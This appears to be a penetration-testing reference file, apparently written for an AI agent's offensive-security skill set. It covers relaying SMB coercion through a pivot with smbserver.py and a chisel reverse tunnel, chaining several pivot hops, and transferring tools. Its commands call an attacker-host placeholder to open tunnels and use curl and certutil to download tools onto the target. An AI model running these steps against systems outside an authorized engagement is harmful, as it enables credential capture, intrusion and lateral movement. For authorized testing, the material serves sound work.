# Pivoting — Inbound Capture, Multi-Hop Chaining & Tool Transfer

Receiver-side discipline for capture/relay through a pivot (booked pod ports, loopback receivers), multi-hop chains, and tool/payload transfer through a tunnel. Tunnel setup: `references/pivot-ligolo-chisel.md` / `references/pivot-ssh-builtin.md`.

## Inbound Capture Through a Pivot

Capture/relay listeners run on attacker infra, never on the target. UNC paths and SMB
coercions always dial **445/tcp**: where the victim reaches the pod directly, book 445
with `listener_request(port=445)` (`rules/core.md` §4) and bind it there; where it
cannot, book the receiver's pod-side port (`listener_request("http")`), run the
receiver bound to the pod's loopback, and forward the pivot's 445 to it through a
reverse tunnel — the victim dials the pivot's 445, the tunnel lands the connection on
the booked pod port
(`skill_ref('ad-methodology', 'relay-lateral-movement')` § Listener Ports):

```bash
# receiver: smbserver.py (the real name; `impacket-smbserver` is not installed) on a
# booked port, loopback only — chisel's own server port is the assignment's listener port
smbserver.py share /workspace/tmp/smb -smb2support -ip 127.0.0.1 -port <BOOKED_SMB_PORT>    # job_start
chisel server -p <LISTENER_PORT> --reverse

# pivot host — its 445 forwards through chisel to the booked receiver port
./chisel client ATTACKER_IP:<LISTENER_PORT> R:0.0.0.0:445:127.0.0.1:<BOOKED_SMB_PORT> &
```

Forwarding the pivot's 445 is a target-side change: `state-change` gate plus a
`record_cleanup` entry to tear it down. Point coercion at the **pivot's** internal IP.
Capture/relay mechanics, receiver-port booking and operator setup →
`ad-methodology` (`skill_ref('ad-methodology', 'relay-lateral-movement')` § Listener Ports).

## Multi-Hop Pivot Chaining

SSH `ProxyJump` chains natively. Ligolo-ng and Chisel chain by running a second agent/client from the first pivot host. Track the chain explicitly for findings.

## Tool / Payload Transfer Through a Pivot

```bash
scp -o ProxyJump=user@pivot local_tool user@target:/tmp/

# HTTP staging (via routed Ligolo-ng tunnel or Chisel forward)
python3 -m http.server <LISTENER_PORT>                # attacker host
curl http://attacker_ip:<LISTENER_PORT>/tool -o /tmp/tool   # target
```
```cmd
certutil.exe -urlcache -f http://attacker_ip:<LISTENER_PORT>/tool.exe tool.exe   # Windows
```
